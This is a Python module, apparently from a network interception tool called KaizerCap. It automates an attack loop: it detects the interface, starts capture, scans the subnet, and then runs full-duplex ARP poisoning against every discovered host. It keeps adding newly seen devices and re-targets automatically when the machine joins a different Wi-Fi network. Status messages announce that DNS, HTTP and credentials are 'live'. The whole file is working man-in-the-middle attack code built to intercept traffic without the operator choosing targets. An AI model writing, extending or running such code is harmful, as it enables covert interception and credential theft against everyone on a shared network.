"""Autopilot: make KaizerCap useful the moment it opens.

The traditional flow is: pick a card, pick a target, start capture, start ARP
spoofing, add DNS rules. That is exactly the workflow this project is not.
The autopilot does all of it in one background loop:

1. detect the interface with a default route
2. start passive capture
3. ARP-sweep the subnet and resolve hostnames (repeatedly)
4. if the process is elevated and a gateway MAC is known, begin full-duplex
   ARP interception of every discovered host
5. keep the poison target list in sync as new hosts appear

Every step is reported as an ``auto`` event so the UI can show what is
happening without the operator pressing anything.
"""

from __future__ import annotations

import threading
import time
from typing import Any

from .. import util
from . import netinfo
from .events import EventBus, K


class AutoPilot:
    PHASE_OFF = "off"
    PHASE_STARTING = "starting"
    PHASE_DETECTING = "detecting"
    PHASE_PASSIVE = "passive"
    PHASE_DISCOVERING = "discovering"
    PHASE_INTERCEPTING = "intercepting"
    PHASE_LIMITED = "limited"
    PHASE_ERROR = "error"

    def __init__(self, session: Any, bus: EventBus | None = None, *,
                 intercept: bool = True, discover_every: float = 45.0):
        self.session = session
        self.bus = bus or getattr(session, "bus", None)
        self.intercept = intercept
        self.discover_every = discover_every
        self.enabled = False
        self.phase = self.PHASE_OFF
        self.message = "autopilot is off"
        self._stop = threading.Event()
        self._thread: threading.Thread | None = None
        self._lock = threading.RLock()
        self._last_discover = 0.0
        self._last_gw_try = 0.0
        self._last_mitm_try = 0.0
        self._last_capture_try = 0.0
        self._last_net_check = 0.0
        self._mitm_error = ""
        self._capture_error = ""
        self._targets: set[str] = set()
        self._started_at = 0.0

    # ------------------------------------------------------------------ #
    # public API
    # ------------------------------------------------------------------ #
    def start(self) -> None:
        if self.enabled and self._thread and self._thread.is_alive():
            return
        self.enabled = True
        self._stop.clear()
        self._started_at = time.time()
        self.phase = self.PHASE_STARTING
        self.message = "starting automatic discovery ..."
        self._thread = threading.Thread(target=self._run, name="autopilot", daemon=True)
        self._thread.start()
        self._emit()
        if self.bus:
            self.bus.log("autopilot engaged - detect, discover, intercept", "info")

    def stop(self, restore: bool = True) -> None:
        self.enabled = False
        self._stop.set()
        t = self._thread
        if t and t.is_alive() and t is not threading.current_thread():
            t.join(timeout=3.0)
        self._thread = None
        self.phase = self.PHASE_OFF
        self.message = "autopilot is off"
        if restore:
            try:
                if self.session.poisoner and self.session.poisoner.running:
                    self.session.stop_mitm(restore=True)
            except Exception:
                pass
        self._targets.clear()
        self._emit()
        if self.bus:
            self.bus.log("autopilot disengaged", "info")

    def set_intercept(self, enabled: bool) -> None:
        self.intercept = bool(enabled)
        if enabled and not self.enabled:
            self.start()
        self._emit()

    def status(self) -> dict[str, Any]:
        snap = {}
        try:
            snap = self.session.snapshot()
        except Exception:
            pass
        cap = snap.get("capture") or {}
        info = snap.get("iface") or {}
        return {
            "enabled": self.enabled,
            "intercept": self.intercept,
            "phase": self.phase,
            "message": self.message,
            "admin": util.is_admin(),
            "iface": info.get("name", ""),
            "ip": info.get("ip", ""),
            "gateway": info.get("gateway", ""),
            "hosts": snap.get("hosts", 0),
            "sites": snap.get("sites", 0),
            "creds": snap.get("creds", 0),
            "dns": snap.get("dns_hits", 0),
            "packets": cap.get("packets", 0),
            "pps": cap.get("pps", 0),
            "mitm": bool(snap.get("mitm")),
            "capturing": bool(snap.get("capturing")),
            "uptime": round(time.time() - self._started_at, 1) if self._started_at else 0.0,
            "error": self._mitm_error or self._capture_error,
        }

    # ------------------------------------------------------------------ #
    # loop
    # ------------------------------------------------------------------ #
    def _run(self) -> None:
        while not self._stop.is_set():
            try:
                self._tick()
            except Exception as exc:
                self.phase = self.PHASE_ERROR
                self.message = f"autopilot error: {exc}"
                if self.bus:
                    self.bus.log(self.message, "error")
            self._emit()
            self._stop.wait(1.0)

    def _tick(self) -> None:
        sess = self.session

        # 0. follow the link ---------------------------------------------- #
        # A laptop that moves from one Wi-Fi network to another changes its
        # address, subnet and gateway while the process keeps running. Stale
        # state here means capturing the wrong card and poisoning the wrong
        # gateway, so re-arm whenever the detected interface moves.
        if (self._last_net_check == 0.0
                or (time.time() - self._last_net_check) > 5.0):
            self._last_net_check = time.time()
            fresh = self._fresh_network()
            if fresh is not None:
                self._rearm(fresh)
                return

        # 1. interface ---------------------------------------------------- #
        if not sess.info:
            self.phase = self.PHASE_DETECTING
            self.message = "detecting the active interface ..."
            info = sess.autodetect()
            if not info:
                self.phase = self.PHASE_ERROR
                self.message = "no usable interface found"
                return
            self._last_discover = 0.0

        info = sess.info
        if not info:
            return

        # 2. capture ------------------------------------------------------ #
        if not (sess.capture and sess.capture.running):
            if sess.capture is None:
                try:
                    sess.autodetect(info.key)
                except Exception:
                    pass
            if sess.capture and not sess.capture.running and (
                    time.time() - self._last_capture_try) > 12.0:
                self._last_capture_try = time.time()
                self.message = f"starting capture on {info.name} ..."
                if not sess.start_capture():
                    if not self._capture_error:
                        self._capture_error = ("capture could not start - Npcap and "
                                               "Administrator are required to listen")
                        if self.bus:
                            self.bus.log(self._capture_error, "warn")
            elif sess.capture and sess.capture.running:
                self._capture_error = ""

        # 3. discovery ---------------------------------------------------- #
        if self._last_discover == 0.0 or (time.time() - self._last_discover) > self.discover_every:
            self._last_discover = time.time()
            self.phase = self.PHASE_DISCOVERING
            self.message = f"scanning {info.cidr or 'LAN'} for devices ..."
            try:
                sess.scan_hosts(resolve=True)
            except Exception:
                pass

        # 4. gateway MAC -------------------------------------------------- #
        if info.gateway and not info.gateway_mac and (time.time() - self._last_gw_try) > 8.0:
            self._last_gw_try = time.time()
            try:
                sess.refresh_gateway()
            except Exception:
                pass

        # 5. interception -------------------------------------------------- #
        admin = util.is_admin()
        if not admin:
            self.phase = self.PHASE_LIMITED
            self.message = (self._capture_error
                            or "passive recon - restart as Administrator to intercept")
            return

        if not self.intercept:
            self.phase = self.PHASE_PASSIVE
            self.message = f"watching {info.name} - {sess.table.count()} hosts"
            return

        mitm_running = bool(sess.poisoner and sess.poisoner.running)
        if not mitm_running and (time.time() - self._last_mitm_try) > 12.0:
            self._last_mitm_try = time.time()
            if not info.gateway:
                self.phase = self.PHASE_LIMITED
                self.message = "no gateway on this interface - cannot intercept"
                return
            if sess.table.count() < 1:
                self.phase = self.PHASE_DISCOVERING
                self.message = "waiting for devices before intercepting ..."
                return
            ok, reason = sess.start_mitm(None, fullduplex=True, interval=1.1)
            if ok:
                self._mitm_error = ""
                self._targets = {h.ip for h in sess.table.all()
                                 if h.mac and not h.is_self and not h.is_gateway}
                if self.bus:
                    self.bus.log(f"autopilot intercepting {len(self._targets)} hosts", "warn")
            else:
                self._mitm_error = reason
                self.phase = self.PHASE_LIMITED
                self.message = f"intercept not possible: {reason}"
                return

        if sess.poisoner and sess.poisoner.running:
            self._sync_targets()
            self.phase = self.PHASE_INTERCEPTING
            self.message = (f"intercepting {len(self._targets)} device(s) on {info.name} "
                            f"- DNS, HTTP and credentials are live")
            return

        self.phase = self.PHASE_PASSIVE
        self.message = f"watching {info.name} - {sess.table.count()} hosts"

    def _fresh_network(self) -> Any | None:
        """Return the new best interface when the link has moved, else None."""
        info = self.session.info
        if info is None:
            return None
        try:
            fresh = netinfo.detect(self.session.iface_pref)
        except Exception:
            return None
        if fresh is None:
            return None
        old = (info.key, info.ip, info.cidr or "", info.gateway or "")
        new = (fresh.key, fresh.ip, fresh.cidr or "", fresh.gateway or "")
        return fresh if new != old else None

    def _rearm(self, fresh: Any) -> None:
        sess = self.session
        where = f"{fresh.name} {fresh.ip} gw {fresh.gateway or '-'}"
        self.phase = self.PHASE_DETECTING
        self.message = f"network changed - re-arming on {where}"
        if self.bus:
            self.bus.log(f"network change detected - re-arming on {where}", "warn")
            self.bus.alert("Network changed",
                           f"Now following {where}. Capture and interception "
                           "were restarted on the new link.", "info")
            try:
                self.bus.emit(K.STATE, {"what": "network", "iface": fresh.name,
                                        "ip": fresh.ip, "gateway": fresh.gateway})
            except Exception:
                pass
        try:
            if sess.poisoner and sess.poisoner.running:
                sess.stop_mitm(restore=True)
        except Exception:
            pass
        self._targets.clear()
        self._last_discover = 0.0
        self._last_gw_try = 0.0
        self._last_mitm_try = 0.0
        self._last_capture_try = 0.0
        try:
            sess.autodetect(fresh.key)
        except Exception as exc:
            self.phase = self.PHASE_ERROR
            self.message = f"could not follow the new network: {exc}"
            return
        if not sess.info:
            return
        try:
            sess.start_capture()
        except Exception:
            pass

    def _sync_targets(self) -> None:
        sess = self.session
        if not sess.info or not sess.poisoner:
            return
        gw = sess.info.gateway
        for h in sess.table.all():
            if not h.mac or h.is_self or h.is_gateway or h.ip == gw:
                continue
            if not util.is_valid_ipv4(h.ip):
                # IPv6 victims are handled by the NDP spoofer, not ARP.
                continue
            if h.ip in self._targets:
                continue
            sess.poisoner.add_target(h.ip, h.mac)
            if sess.forwarder:
                sess.forwarder.prime_mac(h.ip, h.mac)
            self._targets.add(h.ip)
            if self.bus:
                self.bus.log(f"autopilot added {h.ip} to the interception list", "info")

    # ------------------------------------------------------------------ #
    # events
    # ------------------------------------------------------------------ #
    def _emit(self) -> None:
        if not self.bus:
            return
        try:
            self.bus.emit(K.AUTO, self.status())
        except Exception:
            pass
